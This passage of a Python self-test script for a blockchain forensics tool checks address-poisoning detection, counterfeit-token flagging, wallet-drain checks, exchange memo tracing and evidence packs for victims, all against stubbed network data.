        from chainrecon import webapp as _web
        resp = _web.create_app().test_client().get(f"/api/report?address={SUBJ}&chain=btc&depth=3")
        check("the web UI hands over the same case file as a download",
              resp.status_code == 200 and resp.mimetype == "text/html"
              and "attachment" in resp.headers.get("Content-Disposition", "")
              and resp.get_data(as_text=True).count("<rect") == 3,
              f"{resp.status_code} {resp.headers.get('Content-Disposition')}")
    except ImportError:
        print("  SKIP  Flask is not installed")
finally:
    chains.transfers, prices.native_price = real_transfers, real_price

# ---------------------------------------------------------------- Tron paging
section("15. Tron history beyond one page; look-alikes that copy only the ending")
pages = {"n": 0}
def paged(path, params=None, timeout=30):
    pages["n"] += 1
    start = int((params or {}).get("fingerprint") or 0)
    size = 200 if start < 400 else 70                 # the third page is the last, short one
    data = [{"type": "Transfer", "from": OPER, "to": FRESH, "value": "1000000",
             "block_timestamp": (10_000 - start - i) * 1000, "transaction_id": f"p{start + i}",
             "token_info": {"symbol": "USDT", "decimals": 6, "address": "TR7NH"}}
            for i in range(size)]
    return {"data": data, "meta": {"fingerprint": str(start + size)}}
real_get = tron_fetch._get
tron_fetch._get = paged
try:
    got = tron_fetch.token_transfers(FRESH, 1000)
    check("Tron history is read page by page, not just the newest 200",
          len(got) == 470 and pages["n"] == 3 and len({r["hash"] for r in got}) == 470,
          f"{len(got)} rows in {pages['n']} requests")
    pages["n"] = 0
    check("paging stops at the limit asked for",
          len(tron_fetch.token_transfers(FRESH, 300)) == 300 and pages["n"] == 2)
finally:
    tron_fetch._get = real_get

# the third victim of the documented campaign: only the last six characters matched
REAL, TAIL_FAKE = "TFnRntZX6WYTrcWhatJJ7EgMXoNcE1doqb", "TAuaRAcfefpiwgrFAYNy7otjZytVE1doqb"
check("a look-alike copying only the last six characters is strong",
      poisoning.resemblance(REAL, TAIL_FAKE, "tron") == "strong")
check("five shared final characters alone are not",
      poisoning.resemblance(REAL, "TQ" + "z" * 26 + "Z1doqb", "tron") is None)   # shares "1doqb"

# Solana: an SPL transfer names token accounts; the wallets behind them and the
# mint come from the transaction's token balances
USDC_MINT = "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"
OWNER_A, OWNER_B = "WalletAWalletAWalletAWalletAWalletA11111111", "WalletBWalletBWalletBWalletBWalletB11111111"
ACC_A, ACC_B = "TokenAccAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "TokenAccBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"
fake_tx = {"blockTime": 1700000000, "meta": {
    "innerInstructions": [],
    "postTokenBalances": [
        {"accountIndex": 1, "owner": OWNER_A, "mint": USDC_MINT, "uiTokenAmount": {"decimals": 6}},
        {"accountIndex": 2, "owner": OWNER_B, "mint": USDC_MINT, "uiTokenAmount": {"decimals": 6}}]},
    "transaction": {"message": {"accountKeys": [{"pubkey": OWNER_A}, {"pubkey": ACC_A}, {"pubkey": ACC_B}],
        "instructions": [
            {"program": "spl-token", "parsed": {"type": "transfer", "info": {
                "source": ACC_A, "destination": ACC_B, "authority": OWNER_A, "amount": "25000000"}}},
            {"program": "spl-token", "parsed": {"type": "transferChecked", "info": {
                "source": ACC_A, "destination": ACC_B, "authority": OWNER_A, "mint": USDC_MINT,
                "tokenAmount": {"uiAmountString": "1.5", "decimals": 6}}}}]}}}
real_rpc = sol_fetch._rpc
sol_fetch._rpc = lambda method, params, timeout=30: fake_tx
try:
    parsed = sol_fetch._parse_tx("sig1")
    check("SPL transfers are between wallets, not token accounts",
          all(r["from"] == OWNER_A and r["to"] == OWNER_B for r in parsed), str(parsed)[:200])
    check("each SPL transfer carries its mint and symbol",
          all(r["contract"] == USDC_MINT and r["symbol"] == "USDC" for r in parsed))
    check("a plain SPL 'transfer' is scaled by the mint's decimals",
          [r["value"] for r in parsed] == [25.0, 1.5], str([r["value"] for r in parsed]))
finally:
    sol_fetch._rpc = real_rpc

# ---------------------------------------------------------------- TON
section("16. TON: addresses, toncenter, labels, poisoning; fresh reads")
from chainrecon.fetchers import ton as ton_fetch, http as http_mod
BN_UQ = "UQD4uGNdB4a3f52mYOZf0x1nCmdd1DAvrLppL0a1cetTYCQx"      # Binance, self-published
BN_RAW = "0:F8B8635D0786B77F9DA660E65FD31D670A675DD4302FACBA692F46B571EB5360"
BN_EQ = addresses.ton_friendly(BN_RAW, bounceable=True)
check("the three spellings of a TON account are one address",
      addresses.ton_friendly(BN_RAW) == addresses.ton_friendly(BN_EQ) == BN_UQ
      and chains.norm_addr(BN_EQ, "ton") == BN_UQ)
check("a TON address with one character changed fails its checksum",
      not addresses.validate(BN_UQ[:-1] + ("A" if BN_UQ[-1] != "A" else "B"), "ton")[0])
check("TON labels are found whichever spelling is typed",
      all(labels.type_of(a) == "exchange" for a in (BN_UQ, BN_EQ, BN_RAW)))
from chainrecon import assets
USDT_TON = assets.resolve_asset("usdt", "ton")
check("USDT on TON resolves to Tether's jetton master",
      USDT_TON["contract"] == "0:b113a994b5024a16719f69139328eb759596c38a25f59028b146fecdc3621dfe")

OTHER_RAW = "0:" + "ab" * 32
def toncenter(path, params=None, timeout=30):
    if path == "/transactions":
        return {"transactions": [
            {"now": 1700000000, "hash": "AAECAw==",
             "in_msg": {"source": OTHER_RAW, "destination": BN_RAW, "value": "2500000000"},
             "out_msgs": [{"source": BN_RAW, "destination": OTHER_RAW, "value": "1"}]},
            {"now": 1700000100, "hash": "BAUGBw==",
             "in_msg": {"source": None, "destination": BN_RAW, "value": "0"}, "out_msgs": []}]}
    if path == "/jetton/transfers":
        return {"jetton_transfers": [
            {"source": OTHER_RAW, "destination": BN_RAW, "amount": "297500000",
             "jetton_master": USDT_TON["contract"].upper(), "transaction_hash": "CAkKCw==",
             "transaction_now": 1700000200, "aborted": False},
            {"source": OTHER_RAW, "destination": BN_RAW, "amount": "5", "aborted": True,
             "jetton_master": USDT_TON["contract"], "transaction_hash": "x", "transaction_now": 1}]}
    return {}
real_ton_get = ton_fetch._get
ton_fetch._get = toncenter
try:
    nat = ton_fetch.transfers(BN_UQ, 10)
    check("TON transfers come in TON, between canonical addresses; external messages dropped",
          [(r["from"] == addresses.ton_friendly(OTHER_RAW), r["to"] == BN_UQ, r["value"]) for r in nat][:1]
          == [(True, True, 2.5)] and len(nat) == 2 and nat[1]["value"] == 1e-9, str(nat)[:200])
    check("TON transaction hashes are hex, for explorer links", nat[0]["hash"] == "00010203")
    jt = ton_fetch.jetton_transfers(BN_UQ, 10)
    check("USDT on TON: 6 decimals, owner wallets, aborted transfers dropped",
          [(r["symbol"], r["value"], r["to"]) for r in jt] == [("USDT", 297.5, BN_UQ)], str(jt)[:200])
    calls = []
    def ton_paged(path, params=None, timeout=30):
        calls.append(params["offset"])
        left = max(0, 700 - params["offset"])
        return {"transactions": [{"now": 1, "hash": "", "in_msg": {}, "out_msgs": []}] * min(params["limit"], left)}
    ton_fetch._get = ton_paged
    got = ton_fetch._pages("/transactions", "transactions", {}, 1000, ton_fetch.TX_PAGE)
    check("toncenter history is read page after page", len(got) == 700 and calls == [0, 500], str(calls))
    # one transfer, two transactions: the sender's and the receiver's
    msg = {"source": OTHER_RAW, "destination": BN_RAW, "value": "7000000000", "hash": "DQ4PEA=="}
    both_sides = [{"transactions": [{"now": 1700000500, "hash": "ERITFA==", "in_msg": {}, "out_msgs": [msg]}]},
                  {"transactions": [{"now": 1700000500, "hash": "FRYXGA==", "in_msg": msg, "out_msgs": []}]}]
    ton_fetch._get = lambda path, params=None, timeout=30: both_sides.pop(0) if both_sides else {}
    store.save("ton", addresses.ton_friendly(OTHER_RAW), ton_fetch.transfers(OTHER_RAW, 10))
    store.save("ton", BN_UQ, ton_fetch.transfers(BN_UQ, 10))
    seen = [r for r in store.load("ton", BN_UQ) if r["value"] == 7.0]
    check("a TON transfer read from both ends is stored once", len(seen) == 1, str(seen))
finally:
    ton_fetch._get = real_ton_get

check("TON look-alikes are compared as wallets show them (after 'UQ')",
      poisoning._body(BN_RAW, "ton") == BN_UQ[2:] and poisoning._suffix_chars(BN_UQ, "ton") == 6)

# fresh reads (watch, --fresh) must not be answered from the HTTP cache
real_cache_get, real_requests_get = http_mod.cache_get, http_mod.requests.get
class _Resp:
    status_code, headers = 200, {}
    def raise_for_status(self): pass
    def json(self): return {"answer": "fresh"}
http_mod.cache_get = lambda key, max_age: {"answer": "stale"}
http_mod.requests.get = lambda *a, **k: _Resp()
try:
    stale = http_mod.request_json("https://example.invalid/x", {"q": 1})
    http_mod.FRESH = True
    fresh = http_mod.request_json("https://example.invalid/x", {"q": 1})
    check("a fresh read skips the HTTP cache", stale["answer"] == "stale" and fresh["answer"] == "fresh")
finally:
    http_mod.FRESH = False
    http_mod.cache_get, http_mod.requests.get = real_cache_get, real_requests_get

# funder: dust is not funding
from chainrecon import funder as funder_mod
FUNDED = "TFundedFundedFundedFundedFunded11"
chains.transfers = lambda addr, chain="eth", limit=1000, oldest_first=False, **kw: [
    {"from": TL, "to": FUNDED, "value": 0.000001, "timestamp": 1, "hash": "d"},
    {"from": OPER, "to": FUNDED, "value": 50.0, "timestamp": 2, "hash": "f"}] if addr == FUNDED else []
try:
    ff = funder_mod.first_funder(FUNDED, "tron")
    check("the first funder is the first real payment, not a speck of dust",
          ff and ff["funder"] == OPER, str(ff))
finally:
    chains.transfers = real_transfers

# ---------------------------------------------------------------- watch
section("14. watch on Tron: stablecoins, exchanges, dust")
from chainrecon import watch
USDT_TRON = "tr7nhqjekqxgtci8q8zy4pl8otszgjlj6t"
W = "TWatchedWatchedWatchedWatched1111"                 # synthetic
def trc(frm, to, v, ts, contract=USDT_TRON, sym="USDT"):
    return {"from": frm, "to": to, "value": v, "timestamp": ts, "hash": f"{frm[-3:]}{to[-3:]}{ts}{v}",
            "symbol": sym, "contract": contract}
def native_trx(frm, to, v, ts):
    return {"from": frm, "to": to, "value": v, "timestamp": ts, "hash": f"n{frm[-3:]}{ts}", "symbol": "TRX"}
WATCH_ROWS = {"native": [native_trx("TFunderFunderFunderFunderFunder111", W, 50.0, T0)], "tokens": []}
def watch_history(addr, chain="eth", limit=1000, asset=None, **kw):
    return list(WATCH_ROWS["tokens" if asset else "native"]) if addr == W else []
chains.transfers = watch_history
try:
    try:
        watch.add("t" + W[1:].lower(), "tron")
        check("a mistyped address is refused before it is watched", False)
    except watch.WatchError:
        check("a mistyped address is refused before it is watched", True)
    real_validate = watch.addresses.validate
    watch.addresses.validate = lambda a, c: (True, "")   # W is synthetic
    watch.add(W, "tron", "case")
    check("a Tron address is stored with its case intact", W in watch.all_watched())
    WATCH_ROWS["tokens"] = [
        trc(W, OKX_HOT, 900.0, T0 + 100),                                # into an OKX wallet
        trc(W, OKX_HOT, 50.0, T0 + 100),                                 # same second, not lost
        trc(TL, W, 2500.0, T0 + 90, contract="tfakeusdtcontract"),       # counterfeit USDT
        trc("TSomeoneSomeoneSomeoneSomeone1111", W, 120.0, T0 + 80),     # real incoming
    ]
    WATCH_ROWS["native"].append(native_trx(TL, W, 0.000001, T0 + 70))          # poisoning dust
    got = watch.poll_once()
    sev = sorted((e["sev"], e["symbol"], e["value"]) for e in got)
    check("money leaving for an exchange raises HIGH, in USDT",
          ("high", "USDT", 900.0) in sev and ("high", "USDT", 50.0) in sev, str(sev))
    check("counterfeit USDT does not raise an alert",
          not any(e["value"] == 2500.0 for e in got), str(sev))
    check("dust is marked as poisoning, not as funds",
          ("dust", "TRX", 0.000001) in sev and ("info", "USDT", 120.0) in sev, str(sev))
    check("the same events are not reported twice", watch.poll_once() == [])
    watch.addresses.validate = real_validate
finally:
    chains.transfers = real_transfers

# ---------------------------------------------------------------- spam tokens
section("17. Spam and counterfeit tokens")
from chainrecon import spam, prices, render
USDT_TON_RAW = assets.resolve_asset("usdt", "ton")["contract"]
FAKE = "0:" + "fa" * 32
check("the real USDT on TON is never spam, whatever it calls itself",
      spam.verdict("ton", USDT_TON_RAW, "USD₮", "Tether USD") is None)
check("a jetton named USDT that is not Tether's is a counterfeit",
      "counterfeit USDT" in (spam.verdict("ton", FAKE, "$USD₮") or ""))
check("a name that is a link is spam",
      "gramevent.org" in (spam.verdict("ton", FAKE, "GRAM AT GRAMEVENT.ORG", "GRAM AIRDROP") or "").lower())
check("look-alike Cyrillic letters do not hide the link",
      "usdtunlock.com" in (spam.verdict("ton", FAKE, "USDT - usdtunloсk.соm") or ""))   # с, о, м are Cyrillic
check("a Telegram handle as the name is spam", spam.verdict("ton", FAKE, "@BTC25") is not None)
check("the indexer's scam flag is honoured", spam.verdict("ton", FAKE, "CAT", flagged=True) is not None)
check("a jetton named after the chain's own coin is a counterfeit",
      "counterfeit TON" in (spam.verdict("ton", FAKE, "TON") or ""))
check("ordinary tokens are left alone",
      spam.verdict("ton", FAKE, "NOT", "Notcoin") is None and spam.verdict("tron", "tabc", "SUNDOG") is None)
check("USDT on a chain without a registry entry is not called a counterfeit",
      spam.verdict("bsc", "0x" + "12" * 20, "USDT", "Tether USD") is None)
check("a fake USDT is not priced at $1; the real one is",
      prices.token_price("0x" + "ab" * 20, "eth", "USDT") is None
      and prices.token_price(assets.resolve_asset("usdt", "eth")["contract"], "eth", "USDT") == 1.0)
held = [{"symbol": "USDT", "name": "", "contract": USDT_TON_RAW, "net": 10.0, "txs": 1, "spam": None},
        {"symbol": "$USD₮", "name": "", "contract": FAKE, "net": 1e6, "txs": 1,
         "spam": spam.verdict("ton", FAKE, "$USD₮")}]
from rich.console import Console as _Console
_c = _Console(record=True, width=160)
_c.print(render.holdings_table(BN_UQ, "ton", held))
text = " ".join(_c.export_text().split())
check("tokens hides counterfeits and keeps them out of the total",
      "$USD₮" not in text and "1 spam or counterfeit token(s) hidden" in text and "$10.00" in text, text[-300:])

# ---------------------------------------------------------------- exchange memos
section("18. Exchange deposits with a memo; tonapi names")
from chainrecon.labels import tonapi as tonapi_mod
from chainrecon import trace
import time
real_enrich = tonapi_mod.enrich
tonapi_mod.enrich = lambda addrs: None                    # no network in the selftest
KUCOIN_TON = "UQCA1BI4QRZ8qYmskSRDzJmkucGodYRTZCf_b9hckjla6Yug"
DRAINER = addresses.ton_friendly("0:" + "dd" * 32)
try:
    def memo_center(path, params=None, timeout=30):
        if path == "/transactions":
            return {"transactions": [{"now": 1700000900, "hash": "AQID", "in_msg": {}, "out_msgs": [
                {"source": "0:" + "dd" * 32, "destination": KUCOIN_TON, "value": "1280000000000", "hash": "BAUG",
                 "message_content": {"decoded": {"type": "text_comment", "comment": "2093842166\x00"}}}]}]}
        if path == "/jetton/transfers":
            return {"jetton_transfers": [{"source": "0:" + "dd" * 32, "destination": KUCOIN_TON, "amount": "5000000",
                    "jetton_master": USDT_TON_RAW, "transaction_hash": "BwgJ", "transaction_now": 1700000950,
                    "decoded_forward_payload": {"type": "text_comment", "comment": "777"}}]}
        return {}
    ton_fetch._get = memo_center
    nat, jt = ton_fetch.transfers(DRAINER, 10), ton_fetch.jetton_transfers(DRAINER, 10)
    check("transfer comments are read as memos (TON and jettons), padding stripped",
          nat and nat[0].get("memo") == "2093842166" and jt and jt[0].get("memo") == "777", str(nat + jt)[:200])
    ton_fetch._get = real_ton_get
    store.save("ton", DRAINER, nat)
    check("memos survive the local store", [r.get("memo") for r in store.load("ton", DRAINER)] == ["2093842166"])

    chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: \
        (nat if asset is None else []) if addr == DRAINER else []
    deps = chains.exchange_deposits(DRAINER, "ton")
    check("a deposit with a memo to an exchange wallet is reported with its memo",
          [(d["memo"], d["value"], d["txs"]) for d in deps] == [("2093842166", 1280.0, 1)], str(deps))
    check("such a deposit is not mistaken for an exchange deposit *address* (off-ramp)",
          offramp.detect(DRAINER, "ton") is None)
    _tree, fnd = trace.build(DRAINER, "ton", 1, 3)
    check("trace puts the memo on the exchange finding",
          any(f.get("memo") == "2093842166" for f in fnd), str(fnd)[:200])
    chains.transfers = real_transfers

    check("tonapi: an exchange's own name is a label, with memo_required",
          tonapi_mod.classify({"name": "Kucoin 1", "memo_required": True})["type"] == "exchange")
    check("tonapi: a self-chosen .ton name is not a label",
          tonapi_mod.classify({"name": "crypto-exch-io.ton", "interfaces": ["wallet_v3r2"]}) is None)
    check("tonapi: a scam flag wins over any name",
          tonapi_mod.classify({"name": "kucoin-1.ton", "is_scam": True})["type"] == "scam")
    check("tonapi: STON.fi and DeDust contracts are DEXes",
          tonapi_mod.classify({"name": "", "interfaces": ["stonfi_router_v2"]})["type"] == "dex")
    tonapi_mod._load()[addresses.ton_friendly("0:" + "be" * 32)] = {
        "at": time.time(), "day": "2026-10-12", "label": {"name": "Bybit 7", "type": "exchange"}}
    hit = labels.lookup(addresses.ton_friendly("0:" + "be" * 32))
    check("cached tonapi names are labels with their source",
          hit and hit["type"] == "exchange" and hit["source_kind"] == "explorer-tag", str(hit))
finally:
    tonapi_mod.enrich = real_enrich
    ton_fetch._get = real_ton_get
    chains.transfers = real_transfers

# ---------------------------------------------------------------- TON victims
section("19. Victims on TON: notes, gas refunds and NFTs")
from chainrecon import analysis as an_mod, verify as verify_mod
check("contract plumbing and notes are told apart from payments",
      ton_fetch.kind_of("0xd53276db", "", 0.04) == "service"
      and ton_fetch.kind_of("0x00000000", "hello attacker", 0.01) == "message"
      and ton_fetch.kind_of(None, "", 3446.99) == ""
      and ton_fetch.kind_of("0x00000000", "2500 Telegram Stars", 31.75) == "")
COL = addresses.ton_friendly("0:" + "c0" * 32)
VIC, NOTE, REF, NFTV = (addresses.ton_friendly("0:" + h * 32) for h in ("a1", "a2", "a3", "a4"))
victim_rows = [
    {"from": VIC, "to": COL, "value": 50.0, "timestamp": 10, "hash": "v"},
    {"from": NOTE, "to": COL, "value": 0.01, "timestamp": 11, "hash": "n", "memo": "scammer", "kind": "message"},
    {"from": REF, "to": COL, "value": 0.04, "timestamp": 12, "hash": "r", "kind": "service"},
]
real_nfts = ton_fetch.nft_transfers
chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: \
    (victim_rows if asset is None else []) if addr == COL else []
ton_fetch.nft_transfers = lambda addr, limit=1000: [
    {"from": NFTV, "to": COL, "value": 1.0, "symbol": "NFT", "timestamp": 13, "hash": "x", "item": "i1", "contract": "c"},
    {"from": VIC, "to": COL, "value": 1.0, "symbol": "NFT", "timestamp": 14, "hash": "y", "item": "i2", "contract": "c"}]
try:
    got = {r["address"]: r for r in an_mod.collect_sources(COL, "ton", 1, None, min_value=0.0)}
    check("notes and gas refunds are not victims", NOTE not in got and REF not in got, str(list(got))[:200])
    check("NFTs taken are counted, and an NFT-only victim is listed",
          got.get(VIC, {}).get("nfts") == 1 and got.get(NFTV, {}).get("nfts") == 1
          and got[NFTV]["value"] == 0.0, str(got)[:300])
finally:
    chains.transfers = real_transfers
    ton_fetch.nft_transfers = real_nfts

def aborted_center(path, params=None, timeout=30):
    if path == "/nft/transfers":
        return {"nft_transfers": [
            {"old_owner": "0:" + "a4" * 32, "new_owner": "0:" + "c0" * 32, "transaction_aborted": True,
             "transaction_now": 5, "transaction_hash": "AQ==", "nft_address": "0:" + "11" * 32},
            {"old_owner": "0:" + "a4" * 32, "new_owner": "0:" + "c0" * 32, "transaction_aborted": False,
             "transaction_now": 6, "transaction_hash": "Ag==", "nft_address": "0:" + "12" * 32}]}
    return {}
ton_fetch._get = aborted_center
try:
    check("a failed (aborted) NFT transfer is not an NFT taken", len(ton_fetch.nft_transfers(COL, 10)) == 1)
finally:
    ton_fetch._get = real_ton_get

# net vs balance on TON allows each outgoing transaction its fee
out_rows = [{"from": COL, "to": VIC, "value": 1.0, "timestamp": i, "hash": f"o{i}"} for i in range(10)]
chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: \
    [{"from": VIC, "to": COL, "value": 10.1, "timestamp": 0, "hash": "in"}] + out_rows
real_balance = chains.balance
chains.balance = lambda addr, chain="eth": 0.0
try:
    v = verify_mod.reconcile(COL, "ton")
    check("ten outgoing TON transactions may cost 0.1 TON in fees without a mismatch",
          v["status"] != "mismatch", str(v)[:200])
finally:
    chains.transfers = real_transfers
    chains.balance = real_balance

# ---------------------------------------------------------------- drain check
section("20. Was I drained?")
from chainrecon import drain as drain_mod
ME, THIEFW, SHOP = "TVictimVictimVictimVictimVictim111", "TDrainerDrainerDrainerDrainer11111", "TShopShopShopShopShopShopShopSh111"
OTHERS = [f"TOtherVictimOtherVictimOther{i:05d}" for i in range(12)]
T1 = 1790000000
hist = {
    ME: [{"from": SHOP, "to": ME, "value": 500.0, "timestamp": T1 - 9000, "hash": "buy", "symbol": "TRX"},
         {"from": ME, "to": SHOP, "value": 20.0, "timestamp": T1 - 8000, "hash": "pay", "symbol": "TRX"},
         {"from": ME, "to": THIEFW, "value": 300.0, "timestamp": T1, "hash": "d1", "symbol": "USDT", "contract": assets.resolve_asset("usdt", "tron")["contract"].lower()},
         {"from": ME, "to": THIEFW, "value": 50.0, "timestamp": T1 + 4, "hash": "d2", "symbol": "SUN", "contract": "sun"},
         {"from": ME, "to": THIEFW, "value": 479.9, "timestamp": T1 + 9, "hash": "d3", "symbol": "TRX"},
         {"from": SHOP, "to": ME, "value": 40.0, "timestamp": T1 + 7200, "hash": "topup", "symbol": "TRX"},
         {"from": ME, "to": THIEFW, "value": 39.9, "timestamp": T1 + 7230, "hash": "d4", "symbol": "TRX"}],
    THIEFW: [{"from": o, "to": THIEFW, "value": 100.0, "timestamp": T1 + 60 * i, "hash": f"o{i}", "symbol": "TRX"}
             for i, o in enumerate(OTHERS)],
}
def fake_hist(addr, chain="eth", limit=1000, asset=None, **kw):
    rows = hist.get(addr, [])
    tok = asset is not None
    return [r for r in rows if (r.get("contract") is not None) == tok and (ME in (r["from"], r["to"]) if addr == ME else True)]
saved = (chains.transfers, chains.balance, chains.token_holdings)
chains.transfers = fake_hist
chains.balance = lambda addr, chain="eth": 0.0 if addr == ME else 1e6
chains.token_holdings = lambda addr, chain="eth", limit=1000: []
try:
    r = drain_mod.check(ME, "tron")
    check("a burst of signed transfers that empties the wallet is a drain",
          r["verdict"] == "drained" and r["to"] == THIEFW and set(r["assets"]) == {"USDT", "SUN", "TRX"}, str(r)[:300])
    check("the same receiver emptying many wallets in that hour is called a mass drain",
          r["other_wallets_same_hour"] >= 10 and any("mass drain" in x for x in r["reasons"]))
    check("money taken again after a top-up shows the key is still in use",
          r["resweeps"] == 1 and any("still has the key" in x for x in r["reasons"]))
    chains.balance = lambda addr, chain="eth": 480.0
    check("a wallet that still holds its money is not called drained",
          drain_mod.check(ME, "tron")["verdict"] == "no_drain")
finally:
    chains.transfers, chains.balance, chains.token_holdings = saved

# ---------------------------------------------------------------- evidence pack
section("21. Evidence pack for the exchange and the police")
from chainrecon import evidence as ev_mod
VW, COLW, NEXTW, HOTW = "UQvictimvictim", "UQcollector", "UQsecondwallet", "UQkucoinhot"
fake_check = {"address": VW, "chain": "ton", "verdict": "drained", "reasons": [], "to": COLW,
              "to_label": "drainer", "to_type": "scam", "start": 1790707913, "end": 1790707953, "transfers": 2,
              "assets": {"TON": 3447.0}, "nfts": 0, "other_wallets_same_hour": 175, "resweeps": 1,
              "drain_txs": [{"timestamp": 1790707913, "value": 3447.0, "symbol": "TON", "hash": "aa11"}],
              "next": [{"exchange_address": HOTW, "exchange": "KuCoin hot wallet (memo required)", "memo": "2093842166",
                        "value": 1280.0, "txs": 1, "symbol": "TON", "last_ts": 1790787182, "hash": "bb22",
                        "from": NEXTW}]}
real_check = drain_mod.check
drain_mod.check = lambda address, chain, limit=1000: dict(fake_check)
chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: \
    [{"from": COLW, "to": NEXTW, "value": 320.86, "timestamp": 1790786366, "hash": "cc33"}] if addr == COLW else []
try:
    doc = ev_mod.build(VW, "ton")
    en, ru = ev_mod.render_markdown(doc, "en"), ev_mod.render_html(doc, "ru")
    check("the pack names the exchange account by its memo and asks to freeze it",
          "2093842166" in en and "freeze the account identified by deposit memo 2093842166" in en)
    check("the path links every hop to its transaction",
          all(h in en for h in ("aa11", "bb22", "cc33")) and f"{VW} → {COLW} → {NEXTW} → {HOTW}" in en)
    check("the police version is in Russian and points to the exchange's portal",
          "Хищение криптовалюты" in ru and "kucoin.com/legal/requests" in ru)
    check("a mass drain and a re-sweep are stated", "175 other wallets" in en and "still holds the wallet's key" in en)
    check("the victim's details are left blank, not invented", "Name: ____" in en and "UQvictimvictim" in en)
    drain_mod.check = lambda address, chain, limit=1000: {"address": VW, "chain": "ton", "verdict": "no_drain",
                                                          "reasons": []}
    check("no drain, no evidence pack", "No drain was found" in ev_mod.render_markdown(ev_mod.build(VW, "ton")))
finally:
    drain_mod.check = real_check
    chains.transfers = real_transfers

# ---------------------------------------------------------------- tronscan tags
section("22. Tron labels from Tronscan")
from chainrecon.labels import tronscan as ts_mod
check("a Tronscan exchange tag is an exchange label",
      ts_mod.classify({"addressTag": "Binance-Cold 1", "publicTag": "Binance-Cold 1"}) == {"name": "Binance-Cold 1", "type": "exchange"}
      and ts_mod.classify({"addressTag": "Okex 1"})["type"] == "exchange")
check("a red tag makes the address a scam, whatever else it says",
      ts_mod.classify({"addressTag": "Some Name", "redTag": "Phishing"})["type"] == "scam")
check("no tag, no label; a contract's own name is not a tag",
      ts_mod.classify({"name": "TetherToken", "addressTag": "", "redTag": ""}) is None)
TAGGED = "TTaggedTaggedTaggedTaggedTagged111"
ts_mod._load()[TAGGED] = {"at": time.time(), "day": "2026-10-17", "label": {"name": "Bybit-Hot", "type": "exchange"}}
hit = labels.lookup(TAGGED)
check("cached Tronscan tags are labels with their source",
      hit and hit["type"] == "exchange" and hit["source_kind"] == "explorer-tag" and "Tronscan" in hit["source"])
import importlib
real_req = http_mod.request_json
def no_network(*a, **k):
    raise AssertionError("network used")
http_mod.request_json = no_network
try:
    importlib.reload(ts_mod)                   # the real enrich, not the selftest stub
    ts_mod._key = lambda: None
    ts_mod.enrich(["TNoKeyNoKeyNoKeyNoKeyNoKeyNoKey111"])
    check("without a Tronscan key nothing is fetched", True)
except AssertionError as e:
    check("without a Tronscan key nothing is fetched", False, str(e))
finally:
    http_mod.request_json = real_req
    ts_mod.enrich = lambda addrs: None

# ---------------------------------------------------------------- EVM internal transactions
section("23. EVM: internal transactions; failed calls")
from chainrecon import funder as funder23
from chainrecon.fetchers import etherscan as es23
POOL = "0x12d66f87a04a9e220743712ce6d9bb1b5616b8fc"
WD = "0x" + "fb" * 20
real_txs, real_int = es23.get_txs, es23.get_internal_txs
es23.get_txs = lambda address, chain="eth", limit=1000, sort="desc": [
    {"from": WD, "to": "0x" + "aa" * 20, "value": str(5 * 10 ** 16), "timeStamp": "200", "hash": "0xpay", "isError": "0"},
    {"from": WD, "to": "0x" + "bb" * 20, "value": str(10 ** 18), "timeStamp": "150", "hash": "0xfail", "isError": "1"}]
es23.get_internal_txs = lambda address, chain="eth", limit=1000, sort="desc": [
    {"from": POOL, "to": WD, "value": str(97922978921300000), "timeStamp": "100", "hash": "0xwithdraw", "isError": "0"},
    {"from": POOL, "to": WD, "value": "0", "timeStamp": "120", "hash": "0xzero", "isError": "0"}]
chains.transfers = real_transfers
saved_store = chains.USE_STORE
chains.USE_STORE = False
try:
    rows = chains.transfers(WD, "eth", 100)
    check("ETH a contract sent (a mixer withdrawal) is a transfer", any(r["hash"] == "0xwithdraw" and r.get("internal") for r in rows))
    check("a failed call moved nothing, a zero internal call is no transfer",
          not any(r["hash"] in ("0xfail", "0xzero") for r in rows), str([r["hash"] for r in rows]))
    ff = funder23.first_funder(WD, "eth")
    check("the first funder can be a contract: here Tornado Cash", ff and ff["funder"] == POOL, str(ff))
finally:
    es23.get_txs, es23.get_internal_txs = real_txs, real_int
    chains.USE_STORE = saved_store
check("the 0.1 ETH Tornado pool is labelled as such", labels.label_of(POOL) == "Tornado Cash: 0.1 ETH")

# ---------------------------------------------------------------- gas-funding clusters
section("24. EVM clustering by gas funding")
from chainrecon import gascluster
F, A1, A2, A3, NOT_SIB = ("0x" + c * 40 for c in "f123a")
BRIDGE, VICT = "0x" + "b" * 40, "0x" + "e" * 40
t = 1_700_000_000
hist24 = {
    A1: [{"from": F, "to": A1, "value": 0.05, "timestamp": t, "hash": "h1"}],
    A2: [{"from": F, "to": A2, "value": 0.06, "timestamp": t + 600, "hash": "h2"}],
    A3: [{"from": F, "to": A3, "value": 0.04, "timestamp": t + 1200, "hash": "h3"}],
    NOT_SIB: [{"from": "0x" + "9" * 40, "to": NOT_SIB, "value": 1.0, "timestamp": t - 99, "hash": "h0"},
              {"from": F, "to": NOT_SIB, "value": 0.05, "timestamp": t + 50, "hash": "h4"}],
    F: [{"from": F, "to": a, "value": v, "timestamp": ts, "hash": h} for a, v, ts, h in
        ((A1, 0.05, t, "h1"), (A2, 0.06, t + 600, "h2"), (A3, 0.04, t + 1200, "h3"), (NOT_SIB, 0.05, t + 50, "h4"))],
    VICT: [{"from": BRIDGE, "to": VICT, "value": 100.0, "timestamp": t, "hash": "hb", "internal": True}],
}
chains.transfers = lambda addr, chain="eth", limit=1000, oldest_first=False, asset=None, **kw: \
    sorted(hist24.get(addr, []), key=lambda r: r["timestamp"], reverse=not oldest_first) if asset is None else []
try:
    r = gascluster.cluster(A1, "eth")
    sibs = {s["address"] for s in r["siblings"]}
    check("wallets set up by the same wallet are siblings", sibs == {A2, A3}, str(sibs))
    check("a wallet funded first by someone else is not a sibling", NOT_SIB not in sibs)
    check("same-day funding with similar amounts is a strong link", r["strength"] == "strong", r["strength"])
    r = gascluster.cluster(VICT, "eth")
    check("a first funding from a contract links nothing",
          not r["siblings"] and "contract" in r["note"], r["note"])
    rc = gascluster.cluster(F, "eth")
    check("wallets this one funded first are its children",
          {c["address"] for c in rc["children"]} == {A1, A2, A3}, str([c["address"] for c in rc["children"]]))
finally:
